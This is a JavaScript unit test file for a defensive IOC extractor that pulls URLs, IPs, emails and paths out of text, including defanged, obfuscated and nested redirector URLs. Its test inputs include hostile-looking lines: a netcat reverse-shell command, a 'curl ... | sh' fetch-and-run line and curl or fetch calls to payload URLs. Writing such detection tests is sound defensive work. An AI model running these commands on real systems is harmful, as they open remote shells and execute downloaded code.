'use strict';
// ioc-extract.test.js — coverage for `extractInterestingStringsCore`, the
// pure regex-based IOC extractor that runs in both the host (via
// `_extractInterestingStrings`) and the worker shim. Asserting these
// invariants here catches regressions in the worker bundle without
// having to spin up a Worker context.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules, host } = require('../helpers/load-bundle.js');

// `ioc-extract.js` references `IOC`, `safeRegex`, `looksLikeIpVersionString`
// and `stripDerTail` — all from `constants.js`. It also reaches for
// `UrlNormalizeUtil` (a typeof-guarded optional), used to surface the
// canonical form of obfuscated URLs alongside the original. Loading the
// three in this order mirrors the bundle's load order in `scripts/build.py`.
const ctx = loadModules(['src/constants.js', 'src/util/url-normalize.js', 'src/ioc-extract.js']);

const { extractInterestingStringsCore, IOC } = ctx;

/**
 * Helper: collect every `entry.url` whose `type === t` into a sorted array.
 * Sorting makes assertions deterministic regardless of regex match order.
 */
function valuesOfType(findings, t) {
  // `host()` projects vm-realm values into the test runner's realm so
  // assert.deepEqual prototype-identity checks pass. JSON-safe shape only.
  return host(findings.filter(e => e.type === t).map(e => e.url).sort());
}

test('ioc-extract: extracts plain URL with high severity', () => {
  const r = extractInterestingStringsCore(
    'A short note containing https://malicious.example.com/payload.exe and nothing else.'
  );
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes('https://malicious.example.com/payload.exe'),
    `expected URL in findings, got: ${JSON.stringify(urls)}`);
});

test('ioc-extract: extracts email address', () => {
  const r = extractInterestingStringsCore(
    'Forwarded by user@example.org for triage.'
  );
  const emails = valuesOfType(r.findings, IOC.EMAIL);
  assert.deepEqual(emails, ['user@example.org']);
});

test('ioc-extract: extracts IPv4 address', () => {
  const r = extractInterestingStringsCore(
    'Beacon to 192.0.2.55:4444 observed in capture.'
  );
  const ips = valuesOfType(r.findings, IOC.IP);
  assert.ok(ips.some(v => v.startsWith('192.0.2.55')),
    `expected 192.0.2.55 in IPs, got: ${JSON.stringify(ips)}`);
});

test('ioc-extract: refangs hxxps:// → https://', () => {
  // Refanging is a load-bearing analyst affordance: defanged IOCs in
  // threat-intel reports must surface as the canonical URL form. The
  // extractor should add a refanged URL annotated with note: 'Refanged'.
  const r = extractInterestingStringsCore('Indicator: hxxps://evil[.]example[.]com/abc');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes('https://evil.example.com/abc'),
    `expected refanged URL, got: ${JSON.stringify(urls)}`);
  // Confirm the note is present on the refanged entry — it's how the
  // sidebar renders the "Refanged" tag the analyst sees.
  const refangedEntry = r.findings.find(e => e.type === IOC.URL && e.url === 'https://evil.example.com/abc');
  assert.equal(refangedEntry.note, 'Refanged');
});

test('ioc-extract: dedupes against pre-seeded existingValues', () => {
  // Renderers that already pushed an IOC (e.g. PE renderer pushed a URL
  // from the version-info table) pass `existingValues` so the string-scan
  // pass doesn't double-emit. Verify that path.
  const text = 'Already-seen URL: https://example.com/seen';
  const dup = extractInterestingStringsCore(text);
  assert.ok(valuesOfType(dup.findings, IOC.URL).includes('https://example.com/seen'));
  const dedup = extractInterestingStringsCore(text, { existingValues: ['https://example.com/seen'] });
  assert.equal(valuesOfType(dedup.findings, IOC.URL).length, 0);
});

test('ioc-extract: IPs inside URLs are not re-emitted; bare IPs are', () => {
  // `_insideUrl` must stay correct when the URL span list is long — the
  // lookup is a binary search over sorted non-overlapping spans.
  const urls = [];
  for (let i = 1; i <= 40; i++) {
    const oct = i + 10;
    urls.push(`https://cdn.example/p/${oct}?h=203.0.113.${oct}`);
  }
  const text = urls.join(' ') + ' bare 198.51.100.20 end';
  const r = extractInterestingStringsCore(text);
  const ips = valuesOfType(r.findings, IOC.IP);
  assert.ok(ips.some(v => v.startsWith('198.51.100.20')),
    `bare IP missing: ${JSON.stringify(ips)}`);
  assert.equal(
    ips.some(v => v.startsWith('203.0.113.')),
    false,
    `in-URL IPs leaked: ${JSON.stringify(ips)}`,
  );
});

test('ioc-extract: extractor returns shape with droppedByType / totalSeenByType', () => {
  // The shape is consumed by both the host shim and the worker; freezing
  // the surface here catches accidental key renames.
  const r = extractInterestingStringsCore('https://a.example.com');
  assert.ok(Array.isArray(r.findings), 'findings must be array');
  assert.ok(r.droppedByType instanceof Map, 'droppedByType must be Map');
  assert.ok(r.totalSeenByType instanceof Map, 'totalSeenByType must be Map');
});

test('ioc-extract: obfuscated URL emits both original and decoded entries', () => {
  // Hex-integer IP host wrapped in inline unicode escapes — the canonical
  // shape this feature was added to handle. The extractor should surface:
  //   • the original URL annotated as 'Obfuscated URL'
  //   • the decoded URL annotated 'Decoded from unicode-escape, numeric-ip'
  //   • a sibling IOC.IP for the dotted-quad host so GeoIP enrichment fires
  const r = extractInterestingStringsCore(
    'fetch("http://0\\u0078b5\\u00614c9/mh\\u0078"); // dropper'
  );
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(
    urls.some(u => u.startsWith('http://0\\u0078b5')),
    `expected original obfuscated URL, got: ${JSON.stringify(urls)}`
  );
  assert.ok(
    urls.includes('http://0.181.164.201/mhx'),
    `expected decoded URL, got: ${JSON.stringify(urls)}`
  );
  // Sibling IP for the decoded host.
  const ips = valuesOfType(r.findings, IOC.IP);
  assert.ok(
    ips.includes('0.181.164.201'),
    `expected sibling IOC.IP for decoded host, got: ${JSON.stringify(ips)}`
  );
  // The decoded URL entry carries the 'Decoded from …' note.
  const decodedEntry = r.findings.find(
    e => e.type === IOC.URL && e.url === 'http://0.181.164.201/mhx'
  );
  assert.ok(decodedEntry, 'decoded URL entry must exist');
  assert.ok(/^Decoded from /.test(decodedEntry.note),
    `decoded entry note expected to start with "Decoded from ", got ${JSON.stringify(decodedEntry.note)}`);
});

test('ioc-extract: hex-integer IP URL is decoded', () => {
  // 0xC0A80101 = 192.168.1.1 — would normally be rejected by the strict
  // IPv4 scanner; the deobfuscation pass surfaces it via the URL path.
  const r = extractInterestingStringsCore('curl http://0xC0A80101/payload.exe');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(
    urls.includes('http://192.168.1.1/payload.exe'),
    `expected decoded hex-IP URL, got: ${JSON.stringify(urls)}`
  );
});

test('ioc-extract: plain URL is NOT duplicated into a decoded entry', () => {
  // Sanity: a fully clean URL must NOT trigger the obfuscation path.
  const r = extractInterestingStringsCore('https://example.com/foo');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.deepEqual(urls, ['https://example.com/foo']);
});

test('ioc-extract: every finding uses an IOC.* constant for type', () => {
  // Bare strings ('url', 'ip', …) silently break the sidebar filter and
  // STIX/MISP exports — see CONTRIBUTING.md § IOC Push Checklist.
  // This test ensures the extractor never emits a bare-string type even
  // for inputs that exercise every branch.
  const text = [
    'https://evil.example.com/a',
    'mailto:x@y.example',
    '198.51.100.7',
    'C:\\Users\\v\\AppData\\Local\\Temp\\loader.bin',
    '\\\\fileserver\\share\\path',
    'HKLM\\Software\\Run\\Persist',
    'hxxps://defanged[.]example[.]com',
  ].join('\n');
  const r = extractInterestingStringsCore(text);
  const validTypes = new Set(Object.values(IOC));
  for (const e of r.findings) {
    assert.ok(validTypes.has(e.type),
      `non-IOC.* type leaked into findings: ${JSON.stringify(e)}`);
  }
});

// ── Nested-URL-in-query (ClickFix redirector pattern) ────────────────────────
//
// Outer URL on a benign-looking host carrying a percent-encoded inner URL
// in a query parameter. The extractor should surface BOTH URLs so the
// analyst gets the real C2 host, not just the redirector. See
// `processUrl::_scanNestedUrlsInQuery` in src/ioc-extract.js.

test('ioc-extract: nested URL in query param is decoded and surfaced', () => {
  const outer = 'https://example.com/a/b.php?a=https%3A%2F%2Fevil%2Ecom%2F%3Fpayload%3D98174912%26mode%3Dcaptcha';
  const r = extractInterestingStringsCore(`Visit ${outer} for details.`);
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes(outer),
    `expected outer URL in findings, got: ${JSON.stringify(urls)}`);
  const inner = 'https://evil.com/?payload=98174912&mode=captcha';
  assert.ok(urls.includes(inner),
    `expected inner URL '${inner}' in findings, got: ${JSON.stringify(urls)}`);
  const innerEntry = r.findings.find(
    e => e.type === IOC.URL && e.url === inner
  );
  assert.ok(innerEntry, 'inner URL entry must exist');
  assert.equal(innerEntry.severity, 'medium',
    `inner URL severity expected 'medium', got ${innerEntry.severity}`);
  assert.equal(innerEntry.note, 'Nested URL (query param)',
    `inner URL note expected 'Nested URL (query param)', got ${JSON.stringify(innerEntry.note)}`);
});

test('ioc-extract: nested-URL recursion is capped at depth 1', () => {
  // Pathological triple-nesting: ?a=https%3A%2F%2Fb.example%2F%3Fc%3Dhttps…
  // The outer and the first inner must both surface; any third-level URL
  // embedded inside the inner's query is NOT required to appear (cap).
  // This test anchors the depth invariant so fuzz-driven deeper nesting
  // can't blow up the hot loop.
  const innerInner = 'https://c.example/p';
  const inner = `https://b.example/?c=${encodeURIComponent(innerInner)}`;
  const outer = `https://a.example/?a=${encodeURIComponent(inner)}`;
  const r = extractInterestingStringsCore(`${outer}`);
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes(outer), `outer URL missing: ${JSON.stringify(urls)}`);
  assert.ok(urls.includes(inner), `first-level inner URL missing: ${JSON.stringify(urls)}`);
  // Depth cap: innerInner MUST NOT be surfaced (depth 2 blocked).
  assert.ok(!urls.includes(innerInner),
    `depth cap breach — innerInner should not be surfaced: ${JSON.stringify(urls)}`);
});

test('ioc-extract: plain URL with no query does NOT trigger nested scan', () => {
  // Fast-path anchor: a URL without a `?` should not run the decode helper.
  const r = extractInterestingStringsCore('https://clean.example.com/path/to/thing');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.deepEqual(urls, ['https://clean.example.com/path/to/thing']);
});

test('ioc-extract: URL with non-URL query (%20 etc) does NOT trigger nested scan', () => {
  // Fast-path anchor: `?q=some%20search` has percent-encoding but no
  // URL-shape marker (`%3A%2F%2F` / `hxxp`), so the nested decode should
  // short-circuit and only the outer URL lands.
  const r = extractInterestingStringsCore(
    'fetch https://example.com/search?q=loupe%20security for reference.'
  );
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.deepEqual(urls, ['https://example.com/search?q=loupe%20security']);
});

test('ioc-extract: core stays tldts-free — no IOC.DOMAIN emitted directly', () => {
  // Invariant: the core runs in both main and worker bundles. Emitting
  // IOC.DOMAIN from here would require tldts in the worker bundle, which
  // is a deliberate non-goal. The host-side `_backfillUrlSiblings` hook
  // covers domain-sibling derivation. Anchoring this here catches any
  // refactor that accidentally pulls tldts / pushIOC into the core.
  const r = extractInterestingStringsCore('https://example.com/a');
  const domains = r.findings.filter(e => e.type === IOC.DOMAIN);
  assert.equal(domains.length, 0,
    `core must not emit IOC.DOMAIN directly; got: ${JSON.stringify(domains)}`);
});

// ── Unresolved-sentinel rejection ──────────────────────────────────────────
//
// Obfuscation decoders emit `⟨unresolved:NAME⟩` / `⟨VAR:~start,len⟩` /
// `⟨…⟩` sentinels (U+27E8 / U+27E9) in partially-resolved cleartext. The
// encoded-content reassembler (`src/encoded-reassembler.js::analyze`)
// splices this decoder output verbatim into the stitched reconstructed
// script and then calls `extractInterestingStringsCore` on the result.
// The extractor must drop any IOC value carrying a sentinel — a URL
// like `https://⟨unresolved:__cViNLHc⟩/` is not a real pivot. Without
// the gate, these leaked into `novelIocs` and the host's `app-load.js`
// pushed them directly via `pushIOC`, polluting the IOC sidebar.

test('ioc-extract: rejects URL carrying ⟨unresolved:…⟩ sentinel', () => {
  // Reassembled AppleScript-shell output shape — partial resolution
  // leaves the variable name as a ⟨unresolved:…⟩ placeholder inside a
  // real-looking URL.
  const text = 'do shell script "curl https://\u27E8unresolved:__cViNLHc\u27E9/ && '
             + 'curl https://clean.example.com/stage2 | sh"';
  const r = extractInterestingStringsCore(text);
  for (const row of r.findings) {
    assert.ok(!/\u27E8|\u27E9/.test(row.url || ''),
      `no IOC row may carry \u27E8 / \u27E9 sentinel chars; leaked: ${JSON.stringify(row)}`);
  }
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes('https://clean.example.com/stage2'),
    `clean URL must still land; got urls: ${JSON.stringify(urls)}`);
});

test('ioc-extract: rejects CMD-style ⟨VAR:~start,len⟩ substring-op sentinels in URLs', () => {
  const text = 'start http://\u27E8VAR:~0,3\u27E9.example/ && start https://good.example/x';
  const r = extractInterestingStringsCore(text);
  for (const row of r.findings) {
    assert.ok(!/\u27E8|\u27E9/.test(row.url || ''),
      `no IOC row may carry a sentinel; leaked: ${JSON.stringify(row)}`);
  }
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(urls.includes('https://good.example/x'),
    `clean URL must still land; got: ${JSON.stringify(urls)}`);
});

test('ioc-extract: sentinel gate applies to non-URL IOC types too', () => {
  // The gate is inside `add()`, so it covers every type: EMAIL, FILE_PATH,
  // IP, etc. Feed a synthetic line with a sentinel-bearing path alongside
  // a clean URL.
  const text = 'C:\\Users\\\u27E8unresolved:_User\u27E9\\AppData\\malware.exe '
             + 'with real URL https://ok.example/';
  const r = extractInterestingStringsCore(text);
  for (const row of r.findings) {
    assert.ok(!/\u27E8|\u27E9/.test(row.url || ''),
      `no IOC row may carry a sentinel; leaked type=${row.type}: ${JSON.stringify(row)}`);
  }
});


// ── Values as they are: wrappers unwrapped whole, types by shape ──────────

test('ioc-extract: a URL nested in a query ends with its own parameter', () => {
  const r = extractInterestingStringsCore(
    'https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fphishing-site.com%2Flogin&data=05%7C01%7Calice%40contoso.com%7Cabc123\n'
    + 'https://redirect.example.net/go?x=1&to=https%3A%2F%2Fevil.example.org%2Fp%3Fa%3D1%26b%3D2&utm=y\n');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(new Set(urls).has('https://phishing-site.com/login'));
  assert.ok(!urls.some(u => /^https:\/\/phishing-site\.com\/login&data/.test(u)), 'not the outer query: ' + JSON.stringify(urls));
  // A value's own encoded query stays with it.
  assert.ok(new Set(urls).has('https://evil.example.org/p?a=1&b=2'), JSON.stringify(urls));
  const nested = host(r.findings.filter(f => f.type === IOC.URL && /^Nested/.test(f.note || '')).map(f => f.url));
  assert.deepEqual(nested.filter(u => /^https:\/\/evil\.example\.org\//.test(u)), ['https://evil.example.org/p?a=1&b=2']);
});

test('ioc-extract: a URL nested after many parameters is found, the scan bounded by the query\'s characters', () => {
  const params = (n) => Array.from({ length: n }, (_, i) => 'p' + i + '=1').join('&');
  for (const n of [0, 63, 64, 500, 1000]) {
    const r = extractInterestingStringsCore('Click: https://www.google.com/url?' + params(n) + (n ? '&' : '')
      + 'q=https%3A%2F%2Fevil-nested.example%2Fpayload.exe\n');
    const urls = valuesOfType(r.findings, IOC.URL);
    assert.ok(urls.includes('https://evil-nested.example/payload.exe'), n + ': ' + JSON.stringify(urls).slice(0, 200));
  }
  // A value holding a URL as written counts, as the whole query did.
  const raw = extractInterestingStringsCore('https://r.example.net/go?x=%2F&u=https://evil-raw.example/a.exe&z=1\n');
  assert.ok(valuesOfType(raw.findings, IOC.URL).includes('https://evil-raw.example/a.exe'));
  // Hostile: 4,000 empty parameters, then 40 nested URLs: bounded in time
  // and in rows.
  const many = 'https://w.example/?' + '&'.repeat(4000) + Array.from({ length: 40 }, (_, i) => 'u' + i + '=https%3A%2F%2Fn' + i + '.example%2F').join('&');
  const t0 = Date.now();
  const h = extractInterestingStringsCore(many + '\n');
  assert.ok(Date.now() - t0 < 2000);
  assert.ok(valuesOfType(h.findings, IOC.URL).filter(u => /^https:\/\/n\d+\.example/.test(u)).length <= 32);
});

test('ioc-extract: Proofpoint v1 is unwrapped', () => {
  const r = extractInterestingStringsCore('https://urldefense.proofpoint.com/v1/url?u=https://legit-site.org/document.pdf&k=abc123\n'
    + 'https://urldefense.proofpoint.com/v1/url?u=http%3A%2F%2Fa-b.example.com%2Fx&k=1\n');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(new Set(urls).has('https://legit-site.org/document.pdf'), JSON.stringify(urls));
  assert.ok(new Set(urls).has('http://a-b.example.com/x'), JSON.stringify(urls));
});

test('ioc-extract: hostile nesting — a wrapper nested 1,000 deep stays bounded', () => {
  let u = 'https://evil.example.com/final';
  for (let i = 0; i < 1000; i++) u = 'https://eur01.safelinks.protection.outlook.com/?url=' + encodeURIComponent(u) + '&data=05';
  const t0 = Date.now();
  const r = extractInterestingStringsCore(u + '\n');
  assert.ok(Date.now() - t0 < 5000, 'time ' + (Date.now() - t0));
  assert.ok(r.findings.length < 200, 'rows ' + r.findings.length);
  for (const f of r.findings) assert.ok(!/&data=05/.test(f.url) || /^https:\/\/eur01\.safelinks/.test(f.url), 'no value carries another parameter: ' + f.url.slice(0, 120));
});

test('ioc-extract: a defanged value is typed by its shape', () => {
  const r = extractInterestingStringsCore('hxxp[://]www[.]example[.]com/lemon[.]asp?q=435123\n$c2="www[.]evil[.]com"\n69[.]111[.]77[.]33\nbob[@]evil[.]com\n');
  const all = host(r.findings.map(f => f.type + ' ' + f.url));
  assert.ok(all.includes('URL http://www.example.com/lemon.asp?q=435123'));
  assert.ok(all.includes('Domain www.evil.com'), JSON.stringify(all));
  assert.ok(all.includes('IP Address 69.111.77.33'));
  assert.ok(all.includes('Email bob@evil.com'));
  for (const v of ['69.111.77.33', 'evil.com', 'www.evil.com', 'www.example.com/lemon.asp?q=435123']) {
    assert.ok(!all.includes('URL ' + v), 'not a URL: ' + v);
  }
});

test('ioc-extract: a version is not an address; an address next to one is', () => {
  const r = extractInterestingStringsCore([
    '<assemblyIdentity name="a" version="1.0.0.0" />',
    '"Not=A?Brand","24.0.0.0"',
    'ModuleVersion = \'2.5.1.3\'', 'contentVersion: "1.2.3.4"',
    '<Objs Version="1.1.0.1">',
    'connect to 203.0.113.9 now; also 8.8.8.8 and 1.1.1.1',
    'server 45.33.2.0',
  ].join('\n'));
  const ips = valuesOfType(r.findings, IOC.IP);
  assert.deepEqual(ips, ['1.1.1.1', '203.0.113.9', '45.33.2.0', '8.8.8.8']);
  // A flag, or a word that only ends in "version", hides nothing; a `v` on
  // the number and an identifier ending in Version do.
  const r2 = extractInterestingStringsCore([
    "nc -v 45.33.32.156 4444 -e /bin/sh", 'conversion 198.51.100.7', 'subversion: 198.51.100.8',
    'v1.2.3.4', 'server_version=5.6.7.8', '{"server_version":"5.6.7.9"}', 'FileVersion: "9.8.7.6"', "assemblyVersion='4.3.2.1'",
    'VERSION 2.2.2.3', 'build 10.0.19041.1', 'dev9.9.9.9',
  ].join('\n'));
  assert.deepEqual(valuesOfType(r2.findings, IOC.IP), ['198.51.100.7', '198.51.100.8', '45.33.32.156', '9.9.9.9']);
});

test('ioc-extract: a string escape on the end of a URL is not part of it', () => {
  const r = extractInterestingStringsCore('DESCRIPTION:see https://login.example.invalid/verify.aspx\\n and https://a.example.com/x\\n\\t\n');
  const urls = valuesOfType(r.findings, IOC.URL);
  assert.ok(new Set(urls).has('https://login.example.invalid/verify.aspx'), JSON.stringify(urls));
  assert.ok(new Set(urls).has('https://a.example.com/x'));
  assert.ok(!urls.some(u => u.includes('\\')));
  // An escaped backslash before the letter is not an escape: a JSON
  // string's `\\n` is a backslash and an `n`.
  const j = valuesOfType(extractInterestingStringsCore('{"u":"https://a.example.com/b\\\\n"}\n').findings, IOC.URL);
  assert.equal(j.filter(u => u === 'https://a.example.com/b').length, 0, JSON.stringify(j));
  // Linear: a long run of escapes.
  const t0 = Date.now();
  extractInterestingStringsCore('https://a.example.com/' + '\\n'.repeat(200000) + 'x');
  assert.ok(Date.now() - t0 < 5000);
});
